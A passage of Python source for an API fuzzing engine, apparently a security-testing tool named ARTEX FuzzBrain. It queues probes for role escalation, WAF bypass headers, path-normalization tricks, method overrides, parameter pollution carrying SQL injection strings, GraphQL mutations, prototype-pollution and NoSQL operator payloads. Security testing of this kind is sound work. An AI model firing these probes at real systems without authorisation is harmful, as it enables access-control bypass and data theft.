                target = next((x for x in self.targets if x.get("endpoint_id") == eid), None)
                if target is not None:
                    for priv_role in self.roles:
                        if priv_role != "anon" and priv_role != probe_role:
                            self.queue.append(
                                self._make_probe(target, role=priv_role, oracle_hint="bfla_role_escalation")
                            )
                    # Enqueue adaptive WAF/parser-differential headers when encountering 403 blocks
                    for hdr_key, hdr_val in (
                        ("X-Original-URL", str(target.get("path") or "/")),
                        ("X-Rewrite-URL", str(target.get("path") or "/")),
                        ("X-HTTP-Method-Override", "GET"),
                    ):
                        hdrs = dict(target.get("headers") or {})
                        hdrs[hdr_key] = hdr_val
                        self.queue.append(
                            self._make_probe(target, headers=hdrs, role=probe_role, oracle_hint="waf_header_differential")
                        )

        return {
            "shape_hash": shape_hash,
            "leaf_keys": leaf_keys,
            "new_coverage": new_cov,
        }

    def _handle_4xx_validation_repair(
        self, eid: str, status: int, res: dict, probe: dict, body_excerpt: str, shape_hash: str
    ) -> None:
        target = next((x for x in self.targets if x.get("endpoint_id") == eid), None)
        used_schema_retries = self.schema_retry_counts.get(eid, 0)
        if target is None or used_schema_retries >= self.schema_retry_budget:
            return
        sig = f"{eid}:{status}:{shape_hash}"
        if sig in self.solved_validations:
            return
        self.solved_validations.add(sig)
        repair = parse_validation_feedback(
            status,
            res.get("headers") or res.get("response_headers") or {},
            body_excerpt,
        )
        queued_here = 0
        role = str(probe.get("session_role") or self.primary_role)
        if repair.get("set_fields") or repair.get("add_headers") or repair.get("content_type"):
            fix_sig = json.dumps(
                {
                    "f": repair.get("set_fields") or {},
                    "h": repair.get("add_headers") or {},
                    "ct": repair.get("content_type") or "",
                },
                sort_keys=True,
            )
            rkey = (eid, "schema_repair", fix_sig)
            if rkey not in self.auth_retried:
                self.auth_retried.add(rkey)
                cbody = copy.deepcopy(target.get("body") if isinstance(target.get("body"), dict) else {})
                for fk, fv in (repair.get("set_fields") or {}).items():
                    if target.get("method", "GET").upper() in ("POST", "PUT", "PATCH", "DELETE"):
                        parts = str(fk).split(".")
                        cur = cbody
                        for part in parts[:-1]:
                            if not isinstance(cur.get(part), dict):
                                cur[part] = {}
                            cur = cur[part]
                        cur[parts[-1]] = fv
                    else:
                        target.setdefault("query", {})[fk] = fv
                if isinstance(target.get("body"), dict) or target.get("method", "GET").upper() in ("POST", "PUT", "PATCH"):
                    target["body"] = cbody
                hdrs = dict(target.get("headers") or {})
                if repair.get("content_type"):
                    hdrs["Content-Type"] = repair["content_type"]
                hdrs.update(repair.get("add_headers") or {})
                target.setdefault("headers", {}).update(hdrs)
                self.queue.appendleft(
                    self._make_probe(target, headers=hdrs, body=cbody if cbody else None, role=role, oracle_hint="adaptive_schema_repair")
                )
                queued_here += 1
        is_ct_mismatch = (
            status == 415
            or "unsupported media type" in body_excerpt.lower()
            or bool(repair.get("content_type"))
            or bool(repair.get("content_type_candidates"))
        )
        if is_ct_mismatch:
            ct_list = list(repair.get("content_type_candidates") or ([repair["content_type"]] if repair.get("content_type") else []))
            for extra_ct in (
                "application/json", "application/xml", "application/x-www-form-urlencoded",
                "multipart/form-data", "application/merge-patch+json", "application/graphql+json",
                "application/grpc-web", "text/plain",
            ):
                if extra_ct not in ct_list:
                    ct_list.append(extra_ct)
            for ct in ct_list:
                if used_schema_retries + queued_here >= self.schema_retry_budget:
                    break
                rkey = (eid, f"ct:{ct}")
                if rkey not in self.auth_retried:
                    self.auth_retried.add(rkey)
                    hdrs = dict(target.get("headers") or {})
                    hdrs["Content-Type"] = ct
                    self.queue.appendleft(
                        self._make_probe(target, headers=hdrs, role=role, oracle_hint="adaptive_schema_repair")
                    )
                    queued_here += 1
        if queued_here > 0:
            self.schema_retry_counts[eid] = used_schema_retries + queued_here

    def _ingest_graphql_introspection(self, body_excerpt: str) -> None:
        try:
            doc = json.loads(body_excerpt)
        except Exception:
            return
        if not isinstance(doc, dict):
            return
        schema = (doc.get("data") or {}).get("__schema") if isinstance(doc.get("data"), dict) else doc.get("__schema")
        if not isinstance(schema, dict):
            return
        q_name = str((schema.get("queryType") or {}).get("name") or "Query")
        m_name = str((schema.get("mutationType") or {}).get("name") or "Mutation")
        seen_ops = {(op.get("op_type"), op.get("field")) for op in self.graphql_operations}
        for t_def in (schema.get("types") or []):
            if not isinstance(t_def, dict):
                continue
            tname = str(t_def.get("name") or "")
            if tname == q_name:
                op_type = "query"
            elif tname == m_name:
                op_type = "mutation"
            else:
                continue
            for fld in (t_def.get("fields") or []):
                if not isinstance(fld, dict) or not fld.get("name"):
                    continue
                fname = str(fld["name"])
                if fname.startswith("__") or (op_type, fname) in seen_ops:
                    continue
                seen_ops.add((op_type, fname))
                args_list = []
                for a in (fld.get("args") or []):
                    if isinstance(a, dict) and a.get("name"):
                        t_info = a.get("type") or {}
                        args_list.append({
                            "name": str(a["name"]),
                            "type": str(t_info.get("name") or t_info.get("kind") or "String"),
                        })
                self.graphql_operations.append({
                    "op_type": op_type,
                    "field": fname,
                    "args": args_list,
                })

    @staticmethod
    def _path_normalization_variants(path: str) -> list[tuple[str, str]]:
        """Generates structural path-normalization bypass/parser-differential variants."""
        base = path if path.startswith("/") else "/" + path
        q_part = ""
        if "?" in base:
            base, q_part = base.split("?", 1)
        segs = [s for s in base.split("/") if s]
        variants: list[tuple[str, str]] = []
        if segs:
            last = segs[-1]
            prefix = "/" + "/".join(segs[:-1]) if len(segs) > 1 else ""
            variants.append(("dot_segment", f"{prefix}/./{last}"))
            variants.append(("double_slash", f"{prefix}//{last}"))
            variants.append(("semicolon_param", f"{base};artex=1"))
            variants.append(("trailing_slash", f"{base}/" if not base.endswith("/") else base.rstrip("/") or "/"))
            if last and last[0].isalpha():
                enc = f"%{ord(last[0]):02x}{last[1:]}"
                variants.append(("pct_encoded_seg", f"{prefix}/{enc}"))
        else:
            variants.append(("dot_segment", "/./"))
            variants.append(("semicolon_param", "/;artex=1"))
        if q_part:
            return [(tag, f"{vp}?{q_part}") for tag, vp in variants]
        return variants

    def _enqueue_escape_probe(self, target: dict, dedup_tag: str, **kwargs) -> bool:
        eid = str(target.get("endpoint_id") or f"{str(target.get('method') or 'GET').upper()}:{target.get('path') or '/'}")
        key = (eid, dedup_tag)
        if key in self.escape_dispatched:
            return False
        self.escape_dispatched.add(key)
        kwargs.setdefault("priority", 2)
        self.queue.appendleft(self._make_probe(target, **kwargs))
        return True

    def check_stagnation(self) -> dict | None:
        if self.plateau_sec <= 0:
            return None
        elapsed_no_cov = time.monotonic() - self.last_new_cov_ts
        if not self.stagnated and elapsed_no_cov >= self.plateau_sec and self.total_results > 0:
            self.stagnated = True
            # Autonomous stagnation escape over ALL endpoints sorted by sparsest AST coverage first
            ep_shapes = {}
            for e_id, _st, _sh in self.seen_shapes:
                ep_shapes[e_id] = ep_shapes.get(e_id, 0) + 1
            ordered_targets = sorted(
                self.targets,
                key=lambda tgt: (ep_shapes.get(tgt.get("endpoint_id") or f"{str(tgt.get('method') or 'GET').upper()}:{tgt.get('path') or '/'}", 0), str(tgt.get("path") or "")),
            )
            injected_escape = 0
            categories_queued: dict[str, int] = {
                "path_normalization": 0,
                "http_method_override": 0,
                "hpp": 0,
                "graphql_introspection_mutation": 0,
                "nested_schema_stress": 0,
                "content_type_diff": 0,
            }
            for target in ordered_targets:
                if self.max_requests > 0 and injected_escape >= self.max_requests:
                    break
                rendered_path = self._render_path(target)
                method = str(target.get("method") or "GET").upper()
                base_hdrs = dict(target.get("headers") or {})

                # 1. Path normalization structural probes (priority >= 2)
                for norm_tag, norm_path in self._path_normalization_variants(rendered_path):
                    if self._enqueue_escape_probe(
                        target,
                        f"path_norm:{norm_tag}",
                        path=norm_path,
                        role=self.primary_role,
                        oracle_hint="waf_bypass_path_norm",
                        mutated_param="path",
                        mutated_token=norm_path,
                        priority=2,
                    ):
                        injected_escape += 1
                        categories_queued["path_normalization"] += 1

                # 2. HTTP method override probes (headers + _method query override)
                for ov_hdr, ov_val in (
                    ("X-HTTP-Method-Override", "PUT"),
                    ("X-Method-Override", "PATCH"),
                    ("X-HTTP-Method", "DELETE"),
                ):
                    if self._enqueue_escape_probe(
                        target,
                        f"method_override:{ov_hdr}:{ov_val}",
                        method="POST" if method == "GET" else method,
                        path=rendered_path,
                        headers={ov_hdr: ov_val},
                        role=self.primary_role,
                        oracle_hint="waf_bypass_method_override",
                        mutated_param=ov_hdr,
                        mutated_token=ov_val,
                        priority=2,
                    ):
                        injected_escape += 1
                        categories_queued["http_method_override"] += 1
                if self._enqueue_escape_probe(
                    target,
                    "method_override:_method",
                    path=rendered_path,
                    query={"_method": "PUT"},
                    role=self.primary_role,
                    oracle_hint="waf_bypass_method_override",
                    mutated_param="_method",
                    mutated_token="PUT",
                    priority=2,
                ):
                    injected_escape += 1
                    categories_queued["http_method_override"] += 1

                # 3. HTTP Parameter Pollution (HPP) across query & JSON/body parameters
                q_params = [
                    str(p.get("name")) for p in (target.get("parameters") or [])
                    if p.get("name") and str(p.get("in") or "query").lower() == "query"
                ]
                for qk in list((target.get("query") or {}).keys()):
                    if str(qk) not in q_params:
                        q_params.append(str(qk))
                if not q_params and method == "GET":
                    q_params = ["id"]
                for qp in q_params[:3]:
                    sep = "&" if "?" in rendered_path else "?"
                    hpp_path = f"{rendered_path}{sep}{urllib.parse.quote(qp)}=1&{urllib.parse.quote(qp)}=' OR '1'='1"
                    if self._enqueue_escape_probe(
                        target,
                        f"hpp_dup:{qp}",
                        path=hpp_path,
                        role=self.primary_role,
                        oracle_hint="waf_bypass_hpp",
                        mutated_param=qp,
                        mutated_token="' OR '1'='1",
                        priority=2,
                    ):
                        injected_escape += 1
                        categories_queued["hpp"] += 1
                    if self._enqueue_escape_probe(
                        target,
                        f"hpp_bracket:{qp}",
                        path=rendered_path,
                        query={f"{qp}[]": "admin"},
                        role=self.primary_role,
                        oracle_hint="waf_bypass_hpp",
                        mutated_param=f"{qp}[]",
                        mutated_token="admin",
                        priority=2,
                    ):
                        injected_escape += 1
                        categories_queued["hpp"] += 1

                # 4. GraphQL introspection-derived mutations
                is_gql = (
                    "graphql" in rendered_path.lower()
                    or "graphql" in str(base_hdrs.get("Content-Type", "")).lower()
                    or str(target.get("protocol", "")).lower() == "graphql"
                )
                if is_gql:
                    for op in self.graphql_operations[:6]:
                        op_type = op["op_type"]
                        fld = op["field"]
                        op_args = op.get("args") or []
                        arg_pairs = []
                        for a in op_args[:4]:
                            at = str(a.get("type") or "").lower()
                            val_lit = "999999" if ("int" in at or "float" in at) else ('"true"' if "bool" in at else "\"' OR '1'='1\"")
                            arg_pairs.append(f"{a['name']}:{val_lit}")
                        arg_str = f"({','.join(arg_pairs)})" if arg_pairs else ""
                        gql_q = f"{op_type}{{{fld}{arg_str}{{__typename}}}}"
                        if self._enqueue_escape_probe(
                            target,
                            f"gql_intro_mut:{op_type}:{fld}",
                            method="POST",
                            path=rendered_path,
                            body={"query": gql_q},
                            role=self.primary_role,
                            oracle_hint="dag_escape_graphql_mutation",
                            mutated_param=fld,
                            mutated_token=gql_q[:64],
                            priority=3,
                        ):
                            injected_escape += 1
                            categories_queued["graphql_introspection_mutation"] += 1
                    # Fragment-spread & nested query depth escape if no introspection ops captured yet
                    if not self.graphql_operations:
                        frag_q = "query ArtexEscape{...F} fragment F on Query{__schema{types{name fields{name}}}}"
                        if self._enqueue_escape_probe(
                            target,
                            "gql_frag_escape",
                            method="POST",
                            path=rendered_path,
                            body={"query": frag_q},
                            role=self.primary_role,
                            oracle_hint="dag_escape_graphql_mutation",
                            mutated_param="query",
                            mutated_token="fragment F",
                            priority=2,
                        ):
                            injected_escape += 1
                            categories_queued["graphql_introspection_mutation"] += 1

                # 5. Nested schema stress probes (deep nesting, array-wrapped object, prototype-pollution + operator nesting)
                base_body = target.get("body") if isinstance(target.get("body"), dict) else {"id": 1}
                deep_obj = copy.deepcopy(base_body)
                for _ in range(12):
                    deep_obj = {"nested": deep_obj}
                nested_variants = [
                    ("deep_nest", deep_obj),
                    ("array_wrap", [copy.deepcopy(base_body), {"role": "admin", "is_admin": True}]),
                    ("proto_nested", {**copy.deepcopy(base_body), "__proto__": {"is_admin": True}, "filter": {"$ne": None}}),
                ]
                if method in ("POST", "PUT", "PATCH") or isinstance(target.get("body"), dict):
                    for ntag, nbody in nested_variants:
                        if self._enqueue_escape_probe(
                            target,
                            f"nested_schema:{ntag}",
                            method=method if method in ("POST", "PUT", "PATCH") else "POST",
                            path=rendered_path,
                            body=nbody,
                            role=self.primary_role,
                            oracle_hint="waf_bypass_nested_schema",
                            mutated_param=ntag,
                            mutated_token=ntag,
                            priority=2,
                        ):
                            injected_escape += 1
                            categories_queued["nested_schema_stress"] += 1

                # 6. Content-Type parser differential at priority >= 2
                for alt_ct in ("application/xml", "application/x-www-form-urlencoded", "multipart/form-data", "application/merge-patch+json", "application/graphql+json"):
                    if self._enqueue_escape_probe(
                        target,
                        f"ct_diff:{alt_ct}",
                        path=rendered_path,
                        headers={"Content-Type": alt_ct},
                        role=self.primary_role,
                        oracle_hint="waf_bypass_ct_diff",
                        mutated_param="Content-Type",
                        mutated_token=alt_ct,
                        priority=2,
                    ):
                        injected_escape += 1
                        categories_queued["content_type_diff"] += 1

            return {
                "event": "STAGNATION_EVENT",
                "stagnation_seconds": round(elapsed_no_cov, 2),
                "autonomous_escape_probes_queued": injected_escape,
                "escape_categories": categories_queued,
                "last_coverage": {
                    "unique_shapes": len(self.seen_shapes),
                    "endpoints_tested": len(self.endpoints_covered),
                },
            }
        return None

    def export_state(self) -> dict:
        return {
            "seen_shapes": [[e_id, st, sh] for (e_id, st, sh) in sorted(self.seen_shapes)],
            "live_vars": copy.deepcopy(self.live_vars),
            "solved_validations": sorted(self.solved_validations),
            "total_emitted": self.total_emitted,
            "total_results": self.total_results,
        }

    def restore_state(self, state: dict) -> None:
        if not isinstance(state, dict):
            return
        for item in (state.get("seen_shapes") or []):
            if isinstance(item, (list, tuple)) and len(item) == 3:
                try:
                    eid, st, sh = str(item[0]), int(item[1]), str(item[2])
                    self.seen_shapes.add((eid, st, sh))
                    if eid and st > 0:
                        self.endpoints_covered.add(eid)
                except Exception:
                    continue
        raw_vars = state.get("live_vars")
        if isinstance(raw_vars, dict):
            for k, vals in raw_vars.items():
                if isinstance(vals, list):
                    existing = self.live_vars.setdefault(str(k), [])
                    seen_vals = {
                        (str(x.get("val", "")), str(x.get("role", "")), str(x.get("producer_id", "")))
                        for x in existing if isinstance(x, dict)
                    }
                    for v in vals:
                        if isinstance(v, dict):
                            sig = (str(v.get("val", "")), str(v.get("role", "")), str(v.get("producer_id", "")))
                            if sig not in seen_vals:
                                seen_vals.add(sig)
                                existing.append(copy.deepcopy(v))
        for sig in (state.get("solved_validations") or []):
            if sig:
                self.solved_validations.add(str(sig))

    def telemetry(self, is_running: bool = True) -> dict:
        runtime = max(0.001, time.monotonic() - self.started_ts)
        return {
            "event": "TELEMETRY",
            "is_running": is_running,
            "total_requests": self.total_results,
            "rps": round(self.total_results / runtime, 2),
            "unique_shapes": len(self.seen_shapes),
            "endpoints_tested": len(self.endpoints_covered),
            "endpoints_total": len(self.targets),
            "pending_count": len(self.pending),
            "queued_count": len(self.queue),
            "is_stagnated": self.stagnated,
            "runtime_seconds": round(runtime, 2),
        }


def run_oneshot(harness_path: str, max_requests: int, plateau_sec: int, has_oast_bridge: bool = False, state_file: str = "") -> int:
    harness = json.loads(Path(harness_path).read_text(encoding="utf-8"))
    engine = APIFuzzBrainEngine(
        harness,
        max_requests=max_requests,
        plateau_sec=plateau_sec,
        has_oast_bridge=has_oast_bridge,
    )
    if state_file:
        try:
            sf = Path(state_file)
            if sf.is_file():
                engine.restore_state(json.loads(sf.read_text(encoding="utf-8")))
        except Exception:
            pass

    def emit(obj: dict) -> None:
        sys.stdout.write(json.dumps(obj, ensure_ascii=False) + "\n")
        sys.stdout.flush()

    initial = engine.next_batch(batch_size=12)
    if initial:
        emit({"event": "PROBES", "batch": initial})
    emit(engine.telemetry(is_running=True))

    if not initial:
        emit({"event": "BRAIN_DONE", **engine.telemetry(is_running=False), "state": engine.export_state()})
        return 0

    for raw_line in sys.stdin:
        line = raw_line.strip()
        if not line:
            continue
        try:
            msg = json.loads(line)
        except Exception:
            continue
        ev = msg.get("event", "")
        if ev == "STOP":
            emit({"event": "BRAIN_DONE", **engine.telemetry(is_running=False), "state": engine.export_state()})
            return 0
        if ev == "SNAPSHOT":
            emit({"event": "STATE_SNAPSHOT", "state": engine.export_state()})
            continue
        if ev == "RESTORE":
            engine.restore_state(msg.get("state") or {})
            continue
        if ev == "INJECT_SEED":
            seed = msg.get("seed")
            if isinstance(seed, dict):
                engine.handle_inject_seed(seed)
        elif ev == "RESULT":
            engine.handle_result(msg)

        stag = engine.check_stagnation()
        if stag:
            emit(stag)

        nxt = engine.next_batch(batch_size=8)
        if nxt:
            emit({"event": "PROBES", "batch": nxt})
        emit(engine.telemetry(is_running=True))

        if not nxt and not engine.pending and not engine.queue:
            emit({"event": "BRAIN_DONE", **engine.telemetry(is_running=False), "state": engine.export_state()})
            return 0

    emit({"event": "BRAIN_DONE", **engine.telemetry(is_running=False), "state": engine.export_state()})
    return 0


def main():
    ap = argparse.ArgumentParser(description="ARTEX API FuzzBrain Stateful Reasoning Stream")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p_one = sub.add_parser("oneshot")
    p_one.add_argument("--harness", required=True)
    p_one.add_argument("--session-id", default="")
    p_one.add_argument("--max-requests", type=int, default=1000)
    p_one.add_argument("--plateau-sec", type=int, default=60)
    p_one.add_argument("--state-file", default="")
    args = ap.parse_args()
    if args.cmd == "oneshot":
        sys.exit(run_oneshot(args.harness, args.max_requests, args.plateau_sec, has_oast_bridge=bool(args.session_id), state_file=args.state_file))


if __name__ == "__main__":
    main()
